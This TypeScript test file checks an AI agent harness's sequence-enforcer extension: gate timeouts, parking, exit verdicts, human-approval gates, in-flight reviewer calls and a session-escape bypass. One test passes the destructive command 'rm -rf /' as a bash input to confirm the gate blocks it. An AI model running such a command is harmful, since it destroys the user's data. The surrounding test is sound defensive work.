await test("#1770.10 a BYPASSED session (session escape / kill switch) is never parked, never ended, and keeps its watchdog (cycle 2 finding 4, cycle 3 finding 3)", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: "1", AGENT_SESSION_ESCAPE: "1" },
      async () => {
        await handlers.session_start!({}, { sessionManager: { getSessionId: () => "s-esc" } });
        // the skill is pushed AFTER session_start (which resets the stack) — a
        // bypassed session must hold a REAL parked-capable state for this test
        // to mean anything
        _pushSkillForTest("/repo/skills/demo/SKILL.md", AUTO_THEN_VERIFIER(), 1);
        ok(isEnforcementBypassed(), "pre-state: the session escape is ACTIVE");
        const timersBefore = timerCbs.length;
        captureStart();
        try { for (let i = 0; i < 5; i++) handleSequenceTimeout(); } finally { captureStop(); }
        equal(logs.filter((l) => l.includes("parking")).length, 0, "no park in a bypassed session");
        equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "no verdict — the escape must hold");
        equal(auditEntries.filter((e) => e.event === "timeout_park").length, 0);
        equal(_exitRequestsForTest().length, 0, "and NEVER an exit: the escape must not become a delayed termination");
        ok(timerCbs.length >= timersBefore + 5, "the timer is RE-ARMED even while bypassed, so lifting the escape cannot strand the lane");
      },
    );
  } finally { auditRelease(); }
});

await test("#1770.11 checkpoint: gate-mode print lane is bounded ONCE; warn-mode print lane gets the idle line and no verdict (cycle 2 findings 2+5)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  const CKPT = () => [makeStep({ name: "implement", gate: "checkpoint", token_phase: "implement" })];
  try {
    // --- gate mode: bounded, exactly ONE verdict across MANY cap cycles
    auditCapture();
    _pushSkillForTest("/repo/skills/ckpt/SKILL.md", CKPT(), 0);
    _stackForTest()[0]!.stepStartedAt = Date.now() - 60 * 60 * 1000;
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate" }, () => {
      captureStart();
      try { for (let i = 0; i < 9; i++) handleSequenceTimeout(); } finally { captureStop(); }
    });
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 1, "ONE verdict — not one per cap cycle (9 windows = 3 caps)");
    equal(auditEntries.filter((e) => e.event === "sequence_gate_unsatisfiable").length, 1);
    deepEqual(_exitRequestsForTest(), [3], "one exit request, not three");
    equal(auditEntries.filter((e) => e.event === "checkpoint_block_recovery").length, 1, "the pre-existing one-shot park still fires once");
    auditRelease();

    // --- warn mode (the DEFAULT for pi -p): no gate applies, so no verdict —
    // but not silent either (the cycle-2 finding: it was both silent AND unbounded)
    _resetStateForTest();
    auditCapture();
    _pushSkillForTest("/repo/skills/ckpt/SKILL.md", CKPT(), 0);
    _stackForTest()[0]!.stepStartedAt = Date.now() - 60 * 60 * 1000;
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, () => {
      captureStart();
      try { for (let i = 0; i < 6; i++) handleSequenceTimeout(); } finally { captureStop(); }
    });
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "no verdict: warn applies no checkpoint gate, so nothing is blocked");
    equal(logs.filter((l) => l.includes("💤 Idle")).length, 1, "but the lane is VISIBLE — one coalesced idle line (was: nothing at all)");
    ok(/warn mode, where a checkpoint does not block/.test(logs.join("\n")), "and the line says exactly why there is no verdict");
    equal(_exitRequestsForTest().length, 0, "and the default print lane is never ended by an unapplied gate");
  } finally { auditRelease(); }
});

await test("#1770.12 an unanswered long call keeps ONE clock — a second call never renews it (cycle 2 finding 1)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  try {
    _pushSkillForTest("/repo/skills/demo/SKILL.md", AUTO_THEN_VERIFIER(), 1);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate" }, async () => {
      // Two `task` dispatches, neither answering (a blocking reviewer call). The
      // second must NOT restart the clock: renewal is how a retry loop hid a stall.
      await handlers.tool_call!({ toolName: "task", toolCallId: "task-1", input: { prompt: "review" } });
      const first = _inFlightForTest();
      equal(first.length, 1, "an unanswered long call is tracked");
      await handlers.tool_call!({ toolName: "task", toolCallId: "task-2", input: { prompt: "review again" } });
      const second = _inFlightForTest();
      equal(second.length, 2, "BOTH dispatches are outstanding (pi runs sibling calls in parallel)");
      const a = second.find((x) => x.id === "task-1")!;
      equal(a.startedAt, first[0]!.startedAt, "and the FIRST call's clock was not restarted");
      // a BLOCKED long call is not in flight at all (cycle 3 finding 3's root)
      await handlers.tool_result!({ toolName: "task", toolCallId: "task-1", content: [] } as any);
      deepEqual(_inFlightForTest().map((x) => x.id), ["task-2"], "a completed call clears ONLY its own slot, never a sibling\'s");
      const blocked: any = await handlers.tool_call!({ toolName: "bash", toolCallId: "blocked-1", input: { command: "rm -rf /" } });
      equal(blocked?.block, true, "pre-state: the bash call is REFUSED by the gate");
      equal(_inFlightForTest().length, 1, "a refused call leaves no state of its own — the sibling task is still outstanding");
    });
    ok(parkSuppressedByInFlight(1, 0, 60_000), "an outstanding call suppresses while it is young");
    ok(!parkSuppressedByInFlight(1, 7 * 60 * 60 * 1000), "and a phantom entry older than the fleet's 6 h task hard cap stops suppressing — a leak can never be permanent");
  } finally { /* nothing to release */ }
});

await test("#1770.13 a BACKGROUND reviewer + polls (the verdict's own remedy) is never killed at the consecutive bound", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  try {
    _pushSkillForTest("/repo/skills/demo/SKILL.md", AUTO_THEN_VERIFIER(), 1);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, async () => {
      // `task({background:true})` returns at DISPATCH (no tool_result pending — the
      // exact shape #1662 prescribes), then the lane polls task_status.
      await handlers.tool_call!({ toolName: "task", toolCallId: "bg-1", input: { prompt: "review", background: true } });
      await handlers.tool_result!({ toolName: "task", toolCallId: "bg-1", details: { background: true, run_id: "run-1" }, content: [] } as any);
      captureStart();
      try {
        for (let i = 0; i < 3; i++) {
          handleSequenceTimeout();
          await handlers.tool_call!({ toolName: "task_status", toolCallId: `st-${i}`, input: { run_id: "run-1" } });
          await handlers.tool_result!({ toolName: "task_status", toolCallId: `st-${i}`, content: [] } as any);
        }
      } finally { captureStop(); }
    });
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "no verdict while the lane is polling a running reviewer (cycle 3 finding 1)");
    equal(_exitRequestsForTest().length, 0, "and the lane is not ended");
    deepEqual(_inFlightForTest(), [], "a background dispatch is not 'in flight' — the poll streak is what protects it");
  } finally { auditRelease(); }
});

await test("#1770.14 the ungated idle line is per EPISODE — activity ends the episode, so a later idle window logs again", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  try {
    _pushSkillForTest("/repo/skills/auto/SKILL.md", [makeStep({ name: "preflight", gate: "auto" })], 0);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, async () => {
      captureStart();
      try {
        for (let i = 0; i < 3; i++) handleSequenceTimeout();          // episode 1
        await handlers.tool_result!({ toolName: "read", toolCallId: "x", content: [] } as any); // ends it
        for (let i = 0; i < 2; i++) handleSequenceTimeout();          // episode 2
      } finally { captureStop(); }
    });
    equal(logs.filter((l) => l.includes("💤 Idle")).length, 2, "one line per episode: 3 windows → 1, activity, 2 windows → 1 more");
    equal(auditEntries.filter((e) => e.event === "timeout_idle_ungated").length, 2, "and two rows");
    equal(_exitRequestsForTest().length, 0, "still never a verdict for an ungated step");
  } finally { auditRelease(); }
});

await test("#1770.15 a long call IN FLIGHT suppresses the bound at a CHECKPOINT too — a call started before the auto-advance survives into it (final review of cycle 6)", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  try {
    // commit-workflow's real shape: preflight(auto) auto-advances into
    // parallel_check_implement(checkpoint) — and a call started at preflight is
    // still running when the step becomes the checkpoint. The old branch ignored
    // in-flight state here and killed the lane at 30 min.
    _pushSkillForTest("/repo/skills/ckpt/SKILL.md", [makeStep({ name: "implement", gate: "checkpoint", token_phase: "implement" })], 0);
    _stackForTest()[0]!.stepStartedAt = Date.now() - 60 * 60 * 1000;
    _setTokenFileForTest(null);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate" }, async () => {
      await handlers.tool_execution_start!({ toolCallId: "long-1", toolName: "task" }); // in flight across the advance
      captureStart();
      try { for (let i = 0; i < 3; i++) handleSequenceTimeout(); } finally { captureStop(); }
    });
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "no verdict while a reviewer call is running");
    equal(_exitRequestsForTest().length, 0, "the lane is not ended");
    // …and a lane whose call has ENDED is still bounded (the entry is cleared)
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate" }, async () => {
      await handlers.tool_execution_end!({ toolCallId: "long-1", toolName: "task", isError: false });
      captureStart();
      try { for (let i = 0; i < 3; i++) handleSequenceTimeout(); } finally { captureStop(); }
    });
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 1, "once the call is over, a silent checkpoint lane is bounded");
    deepEqual(_exitRequestsForTest(), [3]);
  } finally { auditRelease(); }
});

await test("#1770.16 a gate owner BELOW a sub-skill frame is still bounded — reading a skill must not hide the stall (cycle 4, finding 3)", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  try {
    // parent parked at a verifier step; a `read` at that step (an ESCAPE tool,
    // allowed by the gate) pushes a child whose own step is `auto` — print mode
    // never pops, so a top-only check would hide the parent's gate forever.
    _pushSkillForTest("/repo/skills/parent/SKILL.md", AUTO_THEN_VERIFIER(), 1);
    _pushSkillForTest("/repo/skills/child/SKILL.md", [makeStep({ name: "reading", gate: "auto" })], 0);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, () => {
      captureStart();
      try { for (let i = 0; i < 3; i++) handleSequenceTimeout(); } finally { captureStop(); }
    });
    const verdicts = logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE"));
    equal(verdicts.length, 1, "the parent verifier gate is bounded even though the child frame is on top");
    ok(verdicts[0]!.includes("parent/SKILL.md") && verdicts[0]!.includes("dispatch_reviewers"), "and the verdict names the PARENT skill + its gated step");
    ok(!logs.join("\n").includes("child/SKILL.md\" at step"), "the idle line does not blame the ungated child frame");
    deepEqual(_exitRequestsForTest(), [3]);
  } finally { auditRelease(); }
});

await test("#1770.17 announcements are per ACTIVATION — a skill read again at the same step announces its own park line (cycle 4, finding 4)", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  try {
    const d = tmpDir("reactivate");
    const { wt } = makeWorktreeSkill(
      d,
      `---\nname: reactivate\nsteps:\n  - name: review\n    type: skill\n    gate: verifier\n---\n`,
    );
    const savedCwd = process.cwd();
    try {
      await withEnv(
        { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
        async () => {
          process.chdir(wt);
          captureStart();
          try {
            // first activation: accumulate 2 silent windows (one short of the cap)
            await handlers.tool_call!({ toolName: "read", toolCallId: "a1", input: { path: join(wt, "SKILL.md") } });
            await handlers.tool_result!({ toolName: "read", toolCallId: "a1", content: [] } as any);
            handleSequenceTimeout();
            handleSequenceTimeout();
            equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "no verdict yet");
            // the skill is popped (completed/cleared elsewhere) and read AGAIN
            _stackForTest().length = 0; // the skill is popped; the counters are deliberately NOT reset
            await handlers.tool_call!({ toolName: "read", toolCallId: "a2", input: { path: join(wt, "SKILL.md") } });
            await handlers.tool_result!({ toolName: "read", toolCallId: "a2", content: [] } as any);
            handleSequenceTimeout();
          } finally {
            captureStop();
            process.chdir(savedCwd);
          }
        },
      );
    } finally { /* nothing */ }
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "one silent window on a FRESH activation is not a cap (was: a stale key let the previous activation announce it away)");
    equal(logs.filter((l) => l.includes("parking")).length, 2, "each activation announces its own park line (once per activation-step)");
  } finally { auditRelease(); }
});

await test("#1770.18 a HUMAN gate is reported with its own reason and NEVER bounded — and never mistaken for a lower machine gate (cycle-5 VGATE)", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  try {
    // (a) a human approval step on top, with a verifier step BELOW it: the lane is
    // waiting for a person, so no verdict may be issued and the exit must not fire.
    _pushSkillForTest("/repo/skills/approve/SKILL.md", [makeStep({ name: "review", gate: "verifier" })], 0);
    _pushSkillForTest("/repo/skills/approve/SKILL.md", [makeStep({ name: "start", gate: "human_approval" })], 0);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, () => {
      captureStart();
      try { for (let i = 0; i < 6; i++) handleSequenceTimeout(); } finally { captureStop(); }
    });
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "a lane waiting on a PERSON is never ended");
    equal(_exitRequestsForTest().length, 0, "and no exit request");
    equal(logs.filter((l) => l.includes("💤 Idle")).length, 1, "it is reported once per episode instead");
    equal(auditEntries.filter((e) => e.event === "timeout_idle_human").length, 1, "under its OWN event — not timeout_idle_ungated, whose meaning is 'no gate is applied'");
    equal(auditEntries.filter((e) => e.event === "timeout_idle_ungated").length, 0);
    ok(/HUMAN decision/.test(logs.join("\n")), "with the human reason");
    ok(!/declares NO gate/.test(logs.join("\n")), "and NOT the false 'declares NO gate' text — a human gate blocks everything except read/web/loop_enforcer");

    // (b) a human gate as the only gated frame: same outcome, not '!owner'
    _resetStateForTest();
    auditCapture();
    _pushSkillForTest("/repo/skills/approve/SKILL.md", [makeStep({ name: "start", gate: "human_approval" })], 0);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, () => {
      captureStart();
      try { for (let i = 0; i < 4; i++) handleSequenceTimeout(); } finally { captureStop(); }
    });
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "no verdict");
    ok(/HUMAN decision/.test(logs.join("\n")), "the human reason is emitted for the sole-gated case too");
    equal(_exitRequestsForTest().length, 0);

    // (c) a human gate ABOVE a CHECKPOINT: the checkpoint must not be bounded
    // behind a person (the old branch order did exactly that — final review of
    // cycle 6, blocker 2).
    _resetStateForTest();
    auditCapture();
    _pushSkillForTest("/repo/skills/ckpt/SKILL.md", [makeStep({ name: "implement", gate: "checkpoint", token_phase: "implement" })], 0);
    _stackForTest()[0]!.stepStartedAt = Date.now() - 60 * 60 * 1000;
    _pushSkillForTest("/repo/skills/approve/SKILL.md", [makeStep({ name: "approve", gate: "human_approval" })], 0);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate" }, () => {
      captureStart();
      try { for (let i = 0; i < 6; i++) handleSequenceTimeout(); } finally { captureStop(); }
    });
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "a person above a checkpoint still stops the bound");
    equal(_exitRequestsForTest().length, 0, "no exit");
    ok(auditEntries.filter((e) => e.event === "timeout_idle_human").length >= 1, "reported as human-owned");
    equal(auditEntries.filter((e) => e.event === "checkpoint_block_recovery").length, 0, "and the checkpoint is not parked behind the person");
  } finally { auditRelease(); }
});

await test("#1770.19 PARALLEL sibling calls: a returning sibling never clears a still-running call's liveness (final review, blocker)", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  try {
    _pushSkillForTest("/repo/skills/demo/SKILL.md", AUTO_THEN_VERIFIER(), 1);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, async () => {
      // two reviewers dispatched from one assistant message (pi runs them in PARALLEL)
      await handlers.tool_call!({ toolName: "task", toolCallId: "reviewer-A", input: { prompt: "A" } });
      await handlers.tool_call!({ toolName: "task", toolCallId: "reviewer-B", input: { prompt: "B" } });
      equal(_inFlightForTest().length, 2, "both dispatches are outstanding");
      // B returns while A is still working
      await handlers.tool_result!({ toolName: "task", toolCallId: "reviewer-B", content: [] } as any);
      deepEqual(_inFlightForTest().map((x) => x.id), ["reviewer-A"], "B's result cleared ONLY B — A is still working");
      captureStart();
      try { for (let i = 0; i < 3; i++) handleSequenceTimeout(); } finally { captureStop(); }
      equal(logs.filter((l) => l.includes("parking")).length, 0, "no park while a sibling reviewer is still running");
      equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "and no verdict — the lane is WORKING");
      equal(_exitRequestsForTest().length, 0, "and it is never ended");
      // a long MCP tool is in-flight by construction (it cannot be enumerated)
      await handlers.tool_call!({ toolName: "mcp__seo-intelligence__perplexity_research", toolCallId: "mcp-1", input: {} });
      equal(_inFlightForTest().length, 2, "an mcp__* call counts as in flight too");
    });
  } finally { auditRelease(); }
});

await test("#1770.20 the verdict really EXITS 3 with the marker on stdout — proven in a child PROCESS, not the test seam", async () => {
  const dir = tmpDir("exit-e2e");
  const home = join(dir, "home");
  mkdirSync(home, { recursive: true });
  // ⛔ The driver MUST run inside a real git WORKTREE: the read tracker deactivates
  // in a main checkout ("main checkout — pipeline not activated"), so a driver
  // whose cwd is a normal checkout (every CI job) never activates a skill, never
  // prints the verdict, and exits 0 — the suite went red in CI exactly that way
  // (final review of cycle 10). `makeWorktreeSkill` builds the bare-repo + worktree
  // fixture the other activation tests already use.
  const { wt } = makeWorktreeSkill(
    dir,
    "---\nname: exitfixture\nsteps:\n  - name: dispatch_reviewers\n    type: skill\n    gate: verifier\n---\nbody\n",
  );
  const skill = join(wt, "SKILL.md");
  const driver = join(dir, "driver.mts");
  writeFileSync(
    driver,
    [
      `process.env.HOME = ${JSON.stringify(home)};`,
      `process.env.PI_MODE = "print";`,
      `process.env.AGENT_SEQUENCE_MODE = "warn";`,
      `delete process.env.NODE_ENV;`, // the test seam must NOT be active
      `const mod = await import(${JSON.stringify(join(REPO_ROOT, "extensions/sequence-enforcer/index.ts"))});`,
      `const handlers = {};`,
      `const pi = { on: (ev, h) => { (handlers[ev] ??= []).push(h); } };`,
      `mod.default(pi);`,
      `process.chdir(${JSON.stringify(wt)});`, // a WORKTREE cwd: activation is what the verdict needs
      `const ctx = { cwd: process.cwd() };`,
      `for (const h of handlers.session_start ?? []) await h({}, ctx);`,
      `for (const h of handlers.tool_call ?? []) await h({ type: "tool_call", toolName: "read", toolCallId: "r1", input: { path: ${JSON.stringify(skill)} } }, ctx);`,
      `for (const h of handlers.tool_result ?? []) await h({ type: "tool_result", toolName: "read", toolCallId: "r1", content: [] }, ctx);`,
      `for (let i = 0; i < 3; i++) mod.handleSequenceTimeout({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, ["pi"]);`,
      `setTimeout(() => { console.log("[driver] STILL ALIVE — the verdict did not end the lane"); process.exit(0); }, 1500);`,
    ].join("\n"),
  );
  let status = 0, out = "";
  try {
    out = execFileSync(process.execPath, [...process.execArgv, driver], { cwd: wt, encoding: "utf-8", timeout: 120_000, stdio: ["ignore", "pipe", "pipe"] });
  } catch (e: any) {
    status = typeof e.status === "number" ? e.status : -1;
    out = `${e.stdout ?? ""}${e.stderr ?? ""}`;
  }
  equal(status, 3, "the process EXITED 3 (a real exit, not a recorded request)");
  ok(out.includes("SEQUENCE-GATE-UNSATISFIABLE"), "with the greppable marker on stdout");
  ok(out.includes("ENDING THIS LANE NOW (exit 3)"), "and the explicit ending line");
  ok(!out.includes("STILL ALIVE"), "the deferred fallback never fired");
});

await test("#1770.21 a call blocked by ANOTHER extension (no tool_result ever) cannot disarm the bound — tool_execution_end clears it (final review, blocker)", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  try {
    _pushSkillForTest("/repo/skills/demo/SKILL.md", AUTO_THEN_VERIFIER(), 1);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, async () => {
      // a long call is recorded as in flight…
      await handlers.tool_call!({ toolName: "bash", toolCallId: "peer-blocked", input: { command: "scripts/slow-thing.sh" } });
      equal(_inFlightForTest().length, 1, "pre-state: recorded");
      // …then a LATER extension (skill-enforcer, verification-gate) refuses it, so
      // no tool_result for THIS extension ever arrives. pi still emits
      // tool_execution_end for the call that did not run.
      await handlers.tool_execution_end!({ toolCallId: "peer-blocked", toolName: "bash", isError: true });
      deepEqual(_inFlightForTest(), [], "the phantom entry is GONE — the bound is not disarmed");
      captureStart();
      try { for (let i = 0; i < 3; i++) handleSequenceTimeout(); } finally { captureStop(); }
      equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 1, "and the stall is still bounded after the peer block");
      deepEqual(_exitRequestsForTest(), [3]);
      // per-id: a sibling's end must not clear another call
      await handlers.tool_execution_start!({ toolCallId: "A", toolName: "task" });
      await handlers.tool_execution_start!({ toolCallId: "B", toolName: "task" });
      await handlers.tool_execution_end!({ toolCallId: "B", toolName: "task", isError: false });
      deepEqual(_inFlightForTest().map((x) => x.id), ["A"], "a sibling's end clears only its own id");
    });
  } finally { auditRelease(); }
});

await test("#1770.22 a retry loop of calls blocked by a PEER extension is ACTIVITY — never a silent stall (final review of cycle 7, blocker)", async () => {
  _resetStateForTest();
  auditCapture();
  const { pi, handlers } = fakePi();
  sequenceEnforcer(pi as any);
  try {
    _pushSkillForTest("/repo/skills/demo/SKILL.md", AUTO_THEN_VERIFIER(), 1);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, async () => {
      captureStart();
      try {
        for (let i = 0; i < 12; i++) {
          // the ONLY events a peer-blocked call produces
          await handlers.tool_execution_start!({ toolCallId: `pb-${i}`, toolName: "bash" });
          await handlers.tool_execution_end!({ toolCallId: `pb-${i}`, toolName: "bash", isError: true });
          handleSequenceTimeout();
        }
      } finally { captureStop(); }
    });
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, "a retrying lane is NOT silent — no verdict, however many refusals");
    equal(_exitRequestsForTest().length, 0, "and it is never ended");
    // (driven directly here, so one park line is expected; under the real timer it would not fire at all)
    equal(logs.filter((l) => l.includes("parking")).length, 1, "the park line is announced once, never per refusal");
  } finally { auditRelease(); }
});

await test("#1770.23 INTERACTIVE parity with main: pop for every machine gate, park a checkpoint only when not warn and stalled — never bounded", async () => {
  // main's exact outcomes: pop for non-checkpoint frames; for a checkpoint owner
  // it re-armed and did NOTHING when warn or not yet stalled, and parked when
  // gate/stall — so `pop` and `park` are independent expectations.
  const cases: Array<{ name: string; steps: Step[]; mode?: string; park: boolean; pop: boolean }> = [
    { name: "auto", steps: [makeStep({ name: "a", gate: "auto" })], park: false, pop: true },
    { name: "verifier", steps: [makeStep({ name: "v", gate: "verifier" })], park: false, pop: true },
    { name: "human_approval", steps: [makeStep({ name: "h", gate: "human_approval" })], park: false, pop: true },
    { name: "empty gate", steps: [makeStep({ name: "e", gate: "" })], park: false, pop: true },
    { name: "checkpoint (WARN)", steps: [makeStep({ name: "c", gate: "checkpoint", token_phase: "implement" })], mode: "warn", park: false, pop: false },
    { name: "checkpoint (gate, stalled)", steps: [makeStep({ name: "c", gate: "checkpoint", token_phase: "implement" })], mode: "gate", park: true, pop: false },
  ];
  // ⛔ MULTI-FRAME ordering (final review of cycle 9): main resolved a checkpoint
  // ANYWHERE on the stack before popping, so a checkpoint below another gate frame
  // is PARKED, never popped — the frame above it may be a step a person owns.
  const stackCases: Array<{ name: string; below: Step; above: Step; park: boolean }> = [
    { name: "checkpoint below human_approval", below: makeStep({ name: "c", gate: "checkpoint", token_phase: "implement" }), above: makeStep({ name: "h", gate: "human_approval" }), park: true },
    { name: "checkpoint below verifier", below: makeStep({ name: "c", gate: "checkpoint", token_phase: "implement" }), above: makeStep({ name: "v", gate: "verifier" }), park: true },
  ];
  for (const c of stackCases) {
    _resetStateForTest();
    auditCapture();
    _pushSkillForTest("/repo/skills/below/SKILL.md", [c.below], 0);
    _pushSkillForTest("/repo/skills/above/SKILL.md", [c.above], 0);
    _stackForTest()[0]!.stepStartedAt = Date.now() - 60 * 60 * 1000;
    const depthBefore = _stackForTest().length;
    await withEnv({ PI_MODE: undefined, AGENT_SEQUENCE_MODE: "gate" }, () => {
      captureStart();
      try { handleSequenceTimeout(); } finally { captureStop(); }
    });
    equal(auditEntries.filter((e) => e.event === "checkpoint_block_recovery").length, c.park ? 1 : 0, `${c.name}: the checkpoint below is parked (main's behaviour)`);
    equal(_stackForTest().length, depthBefore, `${c.name}: NOTHING is popped from a stack containing a checkpoint`);
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, `${c.name}: never bounded`);
    equal(_exitRequestsForTest().length, 0, `${c.name}: never an exit`);
    auditRelease();
  }
  for (const c of cases) {
    _resetStateForTest();
    auditCapture();
    _pushSkillForTest("/repo/skills/i/SKILL.md", c.steps, 0);
    _stackForTest()[0]!.stepStartedAt = Date.now() - 60 * 60 * 1000;
    await withEnv({ PI_MODE: undefined, AGENT_SEQUENCE_MODE: c.mode }, () => {
      captureStart();
      try { handleSequenceTimeout(); } finally { captureStop(); }
    });
    const popped = logs.some((l) => l.includes("popping stale")) && _stackForTest().length === 0;
    equal(auditEntries.filter((e) => e.event === "checkpoint_block_recovery").length, c.park ? 1 : 0, `${c.name}: park count matches main`);
    equal(popped, c.pop, `${c.name}: pop matches main`);
    equal(logs.filter((l) => l.includes("SEQUENCE-GATE-UNSATISFIABLE")).length, 0, `${c.name}: interactive is never bounded`);
    equal(_exitRequestsForTest().length, 0, `${c.name}: never an exit`);
    auditRelease();
  }
});

// ── #1868: composed review-enforcer → sequence-enforcer handlers ────────────
// The defect: review-enforcer's #984 gh/quota shim prefixes event.input.command
// with `export PATH=…\n`, and sequence-enforcer's checkpoint escape grammar
// rejects that newline — so the sole token-minting checker can never run at a
// pending checkpoint. These tests drive BOTH real extension factories over ONE
// event object, sequentially (pi runner.js:957-971), with the gh shim active.
section("#1868 composed handlers: checkpoint escape under the #984 PATH shim");

const COMPOSED_ROOT = tmpDir("composed");
const COMPOSED_SHIM_DIR = join(COMPOSED_ROOT, "shim-src");
mkdirSync(COMPOSED_SHIM_DIR, { recursive: true });
writeFileSync(join(COMPOSED_SHIM_DIR, "gh"), "#!/usr/bin/env bash\nexit 0\n", { mode: 0o755 });
const COMPOSED_QUOTA_LAYER = join(COMPOSED_ROOT, "gh-limit");
mkdirSync(COMPOSED_QUOTA_LAYER, { recursive: true });
writeFileSync(join(COMPOSED_ROOT, "gh-limit.py"), "# helper\n");
const COMPOSED_EMPTY_O = join(COMPOSED_ROOT, "empty-O");
mkdirSync(COMPOSED_EMPTY_O, { recursive: true });

// Presence/absence of the quota layer is ALSO the cache invalidation:
// activeGhLimitDir revalidates its cached dir with isGhLimitLayer, so removing
// the fixture's `gh` makes the next resolve honour AGENT_GH_LIMIT_DIR / O.
function composedQuotaLayer(present: boolean) {
  const gh = join(COMPOSED_QUOTA_LAYER, "gh");
  if (present) {
    writeFileSync(gh, "#!/usr/bin/env bash\n# harness-gh-shim-marker\nexec python3 \"$HELPER\" --self \"$SELF_REAL\" -- \"$@\"\n", { mode: 0o755 });
  } else {
    try { rmSync(gh, { force: true }); } catch { /* absent */ }
  }
}

function composedEnv(extra: Record<string, string | undefined> = {}) {
  return {
    PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate",
    AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined,
    AGENT_GH_SHIM: undefined, AGENT_GH_LIMIT: undefined,
    AGENT_GH_SHIM_DIR: COMPOSED_SHIM_DIR,
    AGENT_GH_LIMIT_DIR: undefined,
    O: COMPOSED_EMPTY_O,
    AGENT_INFRA_PATH: REPO_ROOT,
    PARALLEL_CHECK_BIN: undefined,
    PARALLEL_CHECK_REPO: undefined,
    PARALLEL_CHECK_TOKEN_FILE: undefined,
    ...extra,
  };
}

// Compose the two REAL extension factories on ONE pi registrar and dispatch
// handlers sequentially on the SAME event object, stopping on a block (pi
// runner.js:957-971). `middle` registers between them — an actor mutating the
// command after the shim, for the provenance `changed` fixtures.
function composedHandlers(
  order: "review-first" | "seq-first" = "review-first",
  middle: Handler[] = [],
): { toolCall: (ev: any) => Promise<any>; toolResult: (ev: any) => Promise<any> } {
  const registered: Record<string, Handler[]> = {};
  const pi = { on: (name: string, h: Handler) => { (registered[name] ??= []).push(h); } };
  if (order === "review-first") {
    reviewEnforcer(pi as any);
    for (const h of middle) (registered["tool_call"] ??= []).push(h);
    sequenceEnforcer(pi as any);
  } else {
    sequenceEnforcer(pi as any);
    for (const h of middle) (registered["tool_call"] ??= []).push(h);
    reviewEnforcer(pi as any);
  }
  const dispatch = async (name: string, ev: any, ctx?: any) => {
    for (const h of registered[name] ?? []) {
      const r: any = await h(ev, ctx);
      if (r && r.block) return r;
    }
    return undefined;
  };
  return { toolCall: (ev) => dispatch("tool_call", ev), toolResult: (ev) => dispatch("tool_result", ev) };
}

function composedCheckpointSteps(phase: string): Step[] {
  return [
    makeStep({ name: "check", gate: "checkpoint", token_phase: phase }),
    makeStep({ name: "next", gate: "auto" }),
  ];
}

